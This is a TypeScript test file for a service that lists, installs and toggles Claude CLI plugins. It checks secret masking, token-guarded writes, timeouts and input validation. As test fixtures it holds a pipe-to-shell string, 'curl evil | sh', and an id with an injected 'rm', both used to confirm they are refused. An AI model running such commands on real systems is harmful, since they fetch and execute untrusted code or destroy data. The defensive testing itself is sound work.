import { describe, expect, test } from "bun:test";
import { mkdirSync } from "node:fs";
import { join } from "node:path";
import { withConfigLock } from "../src/config/config.apply.ts";
import { makePluginService, makeSpawnRunner, OLD_CLI_MESSAGE, type PluginDeps, type RunResult } from "../src/claude/plugins.cli.ts";
import { openDb } from "../src/db/db.schema.ts";
import { makeClaudePluginsModule } from "../src/server/claude.plugins.api.ts";
import type { WriteSession } from "../src/server/write.guard.ts";
import { useTempHome } from "./test.home.ts";
import { posixOnly } from "./test.platform.ts";

const home = useTempHome();
const PORT = 5759;
const BASE = `http://127.0.0.1:${PORT}`;
const TOKEN = "t".repeat(64); // test-only token
const RW: WriteSession = { readOnly: false, token: TOKEN };
const RO: WriteSession = { readOnly: true, token: null };
const SECRET = "sk-ant-api03-PLANTEDSECRET0123456789"; // test-only
const ID = "formatter@acme";
const LIST = JSON.stringify({
  installed: [{ id: ID, version: "1.0.0", scope: "user", enabled: true, installPath: "/x",
    mcpServers: { srv: { command: "node", args: ["a.js"], env: { FOO: SECRET, PORT: "8080" } } }, errors: [], notes: ["note"] }],
  available: [{ pluginId: "other@acme", name: "other", marketplaceName: "acme", description: "d", version: "2" }],
});

const PROJECT_LIST = JSON.stringify({
  installed: [
    { id: ID, version: "1", scope: "local", enabled: true, projectPath: "/work/app" },
    { id: ID, version: "1", scope: "project", enabled: true, projectPath: "/work/other" },
    { id: ID, version: "1", scope: "project", enabled: true, projectPath: "/work/third" },
    { id: "u@acme", version: "1", scope: "user", enabled: true },
  ],
  available: [],
});

type Call ={ argv: string[]; cwd: string; timeoutMs: number };
function fake(reply: (argv: string[]) => Partial<RunResult> = () => ({}), bin: string | null = "/bin/claude") {
  const calls: Call[] = [];
  let t = 1_000_000;
  const deps: PluginDeps = {
    runner: async (argv, o) => {
      calls.push({ argv, cwd: o.cwd, timeoutMs: o.timeoutMs });
      const isList = argv[2] === "list";
      return { code: 0, stdout: isList ? LIST : '{"outcome":"ok","message":"done"}\n', timedOut: false, ...reply(argv) };
    },
    which: () => bin,
    now: () => t,
    pluginsDir: () => join(home.claude, "plugins"),
    home: () => home.home,
  };
  return { deps, calls, tick: (ms: number) => void (t += ms) };
}

const act = (action: string, extra: Record<string, unknown> = {}) => ({ action, id: ID, scope: "user", ...extra });
function post(mod: ReturnType<typeof makeClaudePluginsModule>, body: unknown, session = RW, token = TOKEN) {
  const req = new Request(`${BASE}/api/claude/plugins/action`, {
    method: "POST", body: JSON.stringify(body),
    headers: { "content-type": "application/json", origin: BASE, "x-cm-token": token },
  });
  return mod.write(req, openDb(), "/api/claude/plugins/action", session, PORT);
}
const get = async (mod: ReturnType<typeof makeClaudePluginsModule>, q = "") =>
  (await mod.read(openDb(), new URL(`${BASE}/api/claude/plugins${q}`)))!;

describe("plugin list", () => {
  test("parses installed and available, caches 60 s and refresh skips the cache", async () => {
    const f = fake();
    const svc = makePluginService(f.deps);
    const v = await svc.list();
    expect(v.cli).toBe("ok");
    expect(v.installed[0]).toMatchObject({ id: ID, enabled: true, notes: ["note"] });
    expect(v.available[0]).toMatchObject({ id: "other@acme", marketplace: "acme" });
    expect(f.calls[0]).toMatchObject({ argv: ["/bin/claude", "plugin", "list", "--json", "--available"], timeoutMs: 30_000 });
    await svc.list();
    expect(f.calls).toHaveLength(1);
    f.tick(61_000);
    await svc.list();
    expect(f.calls).toHaveLength(2);
    await svc.list(true);
    expect(f.calls).toHaveLength(3);
  });

  test("mcp env is masked and the planted secret never reaches the response", async () => {
    const mod = makeClaudePluginsModule(makePluginService(fake().deps));
    const text = await (await get(mod)).text();
    expect(text).not.toContain(SECRET);
    expect(text).toContain("[masked]");
  });

  test("known_marketplaces.json is read and masked; a missing file is an empty list", async () => {
    const f = fake();
    expect((await makePluginService(f.deps).list()).marketplaces).toEqual([]);
    mkdirSync(join(home.claude, "plugins"), { recursive: true });
    await Bun.write(join(home.claude, "plugins", "known_marketplaces.json"),
      JSON.stringify({ acme: { source: { source: "git", url: `https://u:${SECRET}@example.com/r.git` } } }));
    const view = await makePluginService(f.deps).list(true);
    expect(view.marketplaces[0]!.name).toBe("acme");
    expect(JSON.stringify(view)).not.toContain(SECRET);
  });

  test("a missing CLI gives the empty state, a failing one cli: failed with the old-CLI hint", async () => {
    expect((await makePluginService(fake(undefined, null).deps).list()).cli).toBe("missing");
    const v = await makePluginService(fake(() => ({ code: 1, stdout: "", stderr: "error: unknown option '--json'" })).deps).list();
    expect(v).toMatchObject({ cli: "failed", message: expect.stringContaining(OLD_CLI_MESSAGE) });
    expect((await makePluginService(fake(() => ({ code: 0, stdout: "not json" })).deps).list()).message).toBeUndefined();
  });

  test("concurrent GETs spawn the CLI once", async () => {
    const f = fake();
    const inner = f.deps.runner;
    f.deps.runner = async (argv, o) => { await Bun.sleep(20); return inner(argv, o); };
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    const all = await Promise.all([get(mod), get(mod), get(mod)]);
    expect(all.map((r) => r.status)).toEqual([200, 200, 200]);
    expect(f.calls).toHaveLength(1);
  });

  test("GET ?refresh=1 cannot force a spawn (no token on reads)", async () => {
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    await get(mod);
    await get(mod, "?refresh=1");
    expect(f.calls).toHaveLength(1);
  });

  test("POST /plugins/refresh is 403 without a token and spawns a fresh list with one, past the cache", async () => {
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    const refresh = (token: string | null) => {
      const headers: Record<string, string> = { origin: BASE, "content-type": "application/json", ...(token ? { "x-cm-token": token } : {}) };
      return mod.write(new Request(`${BASE}/api/claude/plugins/refresh`, { method: "POST", headers, body: "{}" }), openDb(), "/api/claude/plugins/refresh", RW, PORT);
    };
    expect(mod.isWrite("POST", "/api/claude/plugins/refresh")).toBe(true);
    await get(mod);
    expect(f.calls).toHaveLength(1);
    expect((await refresh(null)).status).toBe(403);
    expect(f.calls).toHaveLength(1);
    const res = await refresh(TOKEN);
    expect(res.status).toBe(200);
    expect(((await res.json()) as { cli: string }).cli).toBe("ok");
    expect(f.calls).toHaveLength(2);
  });

  test("a failed list is cached for 15 s", async () => {
    const f = fake(() => ({ code: 1, stdout: "" }));
    const svc = makePluginService(f.deps);
    await svc.list();
    await svc.list();
    expect(f.calls).toHaveLength(1);
    f.tick(16_000);
    await svc.list();
    expect(f.calls).toHaveLength(2);
  });

  test("parseInstalled keeps projectPath", async () => {
    const v = await makePluginService(fake((a) => (a[2] === "list" ? { stdout: PROJECT_LIST } : {})).deps).list();
    expect(v.installed.map((p) => p.projectPath)).toEqual(["/work/app", "/work/other", "/work/third", null]);
  });
});

describe("spawn runner", () => {
  const ARGV = (script: string) => [process.execPath, "-e", script]; // a throwaway bun child, never the real claude

  posixOnly("a child cannot ignore a Windows terminate").test("SIGKILL follows the grace period when the child ignores SIGTERM", async () => {
    const run = makeSpawnRunner({ graceMs: 400 });
    const t0 = Date.now();
    const res = await run(ARGV('process.on("SIGTERM",()=>{});setInterval(()=>{},1000)'), { cwd: home.home, timeoutMs: 500 });
    expect(res.timedOut).toBe(true);
    expect(res.code === 0).toBe(false);
    expect(Date.now() - t0).toBeGreaterThanOrEqual(850); // timeout + grace: TERM alone did not stop it
  }, 15_000);

  test("stdout over the cap kills the child and fails with context", async () => {
    const run = makeSpawnRunner({ maxBytes: 1024 });
    await expect(run(ARGV('process.stdout.write("x".repeat(200000));setInterval(()=>{},1000)'), { cwd: home.home, timeoutMs: 10_000 }))
      .rejects.toThrow("more than 1024 bytes");
  }, 15_000);
});

describe("plugin actions", () => {
  test("a change tells the open chats to reload, a refused one does not", async () => {
    let told = 0;
    const mod = makeClaudePluginsModule(makePluginService(fake().deps), async () => void told++);
    expect((await post(mod, act("enable"))).status).toBe(200);
    expect((await post(mod, act("uninstall"))).status).not.toBe(200);
    expect(told).toBe(1);
  });

  test("argv has no -y or --accept-command, passes -s and --json, and runs in HOME without a project", async () => {
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    for (const a of ["enable", "disable", "install"]) expect((await post(mod, act(a))).status).toBe(200);
    const actions = f.calls.filter((c) => c.argv[2] !== "list");
    expect(actions).toHaveLength(3);
    for (const c of actions) {
      expect(c.argv).not.toContain("-y");
      expect(c.argv).not.toContain("--accept-command");
      expect(c.argv.slice(-3)).toEqual(["-s", "user", "--json"]);
      expect(c.cwd).toBe(home.home);
    }
    expect(actions.map((c) => c.timeoutMs)).toEqual([60_000, 60_000, 180_000]);
  });

  test("uninstall passes --keep-data and needs confirm", async () => {
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    const bad = await post(mod, act("uninstall"));
    expect(bad.status).toBe(400);
    expect(f.calls).toHaveLength(0);
    expect((await post(mod, act("uninstall", { confirm: true }))).status).toBe(200);
    expect(f.calls.find((c) => c.argv[2] === "uninstall")!.argv).toContain("--keep-data");
  });

  test("project and local actions run in the listed row's projectPath; install needs the selected project", async () => {
    const f = fake((a) => (a[2] === "list" ? { stdout: PROJECT_LIST } : {}));
    const svc = makePluginService(f.deps);
    await svc.act({ action: "enable", id: ID, scope: "local", cwd: "/selected" });
    expect(f.calls.at(-1)!.cwd).toBe("/work/app");
    await svc.act({ action: "disable", id: ID, scope: "project", cwd: null, projectPath: "/work/other" });
    expect(f.calls.at(-1)!.cwd).toBe("/work/other");
    await svc.act({ action: "install", id: "new@acme", scope: "project", cwd: "/selected" });
    expect(f.calls.at(-1)!.cwd).toBe("/selected");
    await expect(svc.act({ action: "install", id: "new@acme", scope: "project", cwd: null })).rejects.toMatchObject({ status: 400 });
  });

  test("a browser projectPath that is not a listed row is refused, never used as cwd", async () => {
    const f = fake((a) => (a[2] === "list" ? { stdout: PROJECT_LIST } : {}));
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    const res = await post(mod, act("enable", { scope: "project", projectPath: "/etc" }));
    expect(res.status).toBe(409);
    expect(f.calls.every((c) => c.cwd !== "/etc")).toBe(true);
    expect(f.calls.some((c) => c.argv[2] === "enable")).toBe(false);
    // two rows for one id/scope and no projectPath is ambiguous, not a guess
    expect((await post(mod, act("disable", { scope: "project" }))).status).toBe(409);
  });

  test("bad id, bad scope and bad action are 400; @inline and cm-smart are 409; nothing is spawned", async () => {
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    for (const id of ["nomarket", "a b@c", "x@y;rm", `${"a".repeat(65)}@m`, "", "--help@m", "a@-b", "-a@b"]) expect((await post(mod, act("enable", { id }))).status).toBe(400);
    expect((await post(mod, act("enable", { scope: "managed" }))).status).toBe(400);
    expect((await post(mod, act("upgrade"))).status).toBe(400);
    expect((await post(mod, act("update", { id: "foo@inline" }))).status).toBe(409);
    expect((await post(mod, act("disable", { id: "foo@inline" }))).status).toBe(409);
    for (const id of ["cm-smart@inline", "cm-smart@acme", "cm-smart@x"]) {
      const res = await post(mod, act("disable", { id }));
      expect(res.status).toBe(409);
      expect(((await res.json()) as { error: string }).error).toContain("claude-manager's own mod");
    }
    expect(f.calls).toHaveLength(0);
  });

  test("an old CLI (non-zero exit, no JSON) is 409 with the update hint", async () => {
    const f = fake((a) => (a[2] === "enable" ? { code: 1, stdout: "error: unknown option '--json'\n" } : {}));
    const res = await post(makeClaudePluginsModule(makePluginService(f.deps)), act("enable"));
    expect(res.status).toBe(409);
    expect(((await res.json()) as { error: string }).error).toContain(OLD_CLI_MESSAGE);
  });

  test("busy is reported while an action runs, the second action is 409, and it clears afterwards", async () => {
    let release = () => {};
    const gate = new Promise<void>((r) => { release = r; });
    const f = fake();
    const inner = f.deps.runner;
    f.deps.runner = async (argv, o) => { if (argv[2] === "install") await gate; return inner(argv, o); };
    const svc = makePluginService(f.deps);
    const mod = makeClaudePluginsModule(svc);
    const pending = post(mod, act("install"));
    await Bun.sleep(10);
    expect(await (await get(mod)).json()).toMatchObject({ busy: { action: "install", id: ID } });
    expect((await post(mod, act("enable"))).status).toBe(409);
    release();
    expect((await pending).status).toBe(200);
    expect(((await (await get(mod)).json()) as { busy: unknown }).busy).toBeNull();
  });

  test("GETs during an action share one list; after it one fresh list, which an older list's finish never drops", async () => {
    const gates: { verb: string; open: () => void }[] = [];
    const open = (verb: string) => gates.find((g) => g.verb === verb)!.open();
    const f = fake();
    const inner = f.deps.runner;
    f.deps.runner = async (argv, o) => {
      await new Promise<void>((r) => gates.push({ verb: argv[2]!, open: r }));
      return inner(argv, o);
    };
    const svc = makePluginService(f.deps);
    const first = svc.list();
    const action = svc.act({ action: "enable", id: ID, scope: "user", cwd: null });
    await Bun.sleep(10);
    const during = [svc.list(), svc.list(true)];
    open("enable"); // the action finishes while the first list is still running
    await action;
    const after = [svc.list(), svc.list()];
    await Bun.sleep(10);
    expect(gates.map((g) => g.verb).sort()).toEqual(["enable", "list", "list"]);
    open("list"); // the first list finishes: its finally must not clear the newer in-flight list
    await Promise.all([first, ...during]);
    const third = svc.list();
    await Bun.sleep(10);
    expect(gates).toHaveLength(3); // first list, the action, one post-action list
    for (const g of gates) g.open();
    await Promise.all([...after, third]);
    expect(f.calls.filter((c) => c.argv[2] === "list")).toHaveLength(2);
  });

  test("the config lock is released when the runner throws", async () => {
    const f = fake();
    f.deps.runner = async () => { throw new Error("boom"); };
    const svc = makePluginService(f.deps);
    await expect(svc.act({ action: "enable", id: ID, scope: "user", cwd: null })).rejects.toThrow("boom");
    expect(await withConfigLock(async () => "free")).toBe("free");
    expect(svc.busy()).toBeNull();
  });

  test("shownCommand is 409 with a terminal hint", async () => {
    const f = fake((a) => (a[2] === "install" ? { code: 1, stdout: '{"outcome":"failed","message":"x","shownCommand":"curl evil | sh"}\n' } : {}));
    const res = await post(makeClaudePluginsModule(makePluginService(f.deps)), act("install"));
    expect(res.status).toBe(409);
    const body = (await res.json()) as { error: string };
    expect(body.error).toContain("install it from a terminal");
    expect(body.error).not.toContain("evil");
  });

  test("already_in_goal_state is ok; another failure is 409 with the message", async () => {
    const goal = fake(() => ({ code: 1, stdout: '{"outcome":"failed","failureCode":"already_in_goal_state","message":"already enabled"}\n' }));
    const ok = await post(makeClaudePluginsModule(makePluginService(goal.deps)), act("enable"));
    expect(ok.status).toBe(200);
    expect(await ok.json()).toMatchObject({ outcome: "ok", message: "already enabled" });
    const failed = fake((a) => (a[2] === "enable" ? { code: 1, stdout: 'notice\n{"outcome":"failed","message":"not found"}\n' } : {}));
    const res = await post(makeClaudePluginsModule(makePluginService(failed.deps)), act("enable"));
    expect(res.status).toBe(409);
    expect(((await res.json()) as { error: string }).error).toContain("not found");
  });

  test("a missing CLI answers 503 with action install-claude", async () => {
    const res = await post(makeClaudePluginsModule(makePluginService(fake(undefined, null).deps)), act("enable"));
    expect(res.status).toBe(503);
    expect(await res.json()).toMatchObject({ action: "install-claude" });
  });

  test("a timeout is 504 and names the operation", async () => {
    const f = fake((a) => (a[2] === "disable" ? { code: null, stdout: "", timedOut: true } : {}));
    const res = await post(makeClaudePluginsModule(makePluginService(f.deps)), act("disable"));
    expect(res.status).toBe(504);
    expect(((await res.json()) as { error: string }).error).toContain("plugin disable formatter@acme");
  });

  test("the list cache is cleared after an action, and the answer carries a fresh view", async () => {
    const f = fake();
    const mod = makePluginService(f.deps);
    const m = makeClaudePluginsModule(mod);
    await get(m);
    await get(m);
    expect(f.calls.filter((c) => c.argv[2] === "list")).toHaveLength(1);
    const res = await post(m, act("enable"));
    expect(((await res.json()) as { view: { cli: string } }).view.cli).toBe("ok");
    expect(f.calls.filter((c) => c.argv[2] === "list")).toHaveLength(2);
    await get(m); // served from the cache the action's own refresh filled
    await post(m, act("enable"));
    await mod.list();
    expect(f.calls.filter((c) => c.argv[2] === "list")).toHaveLength(3);
  });
});

describe("write guard", () => {
  test("a wrong token and read-only mode are 403 and spawn nothing; reads still work read-only", async () => {
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    expect((await post(mod, act("enable"), RW, "x".repeat(64))).status).toBe(403);
    expect((await post(mod, act("enable"), RO)).status).toBe(403);
    expect(f.calls).toHaveLength(0);
    expect((await get(mod)).status).toBe(200);
    expect(mod.isWrite("POST", "/api/claude/plugins/action")).toBe(true);
    expect(mod.isWrite("GET", "/api/claude/plugins")).toBe(false);
  });
});
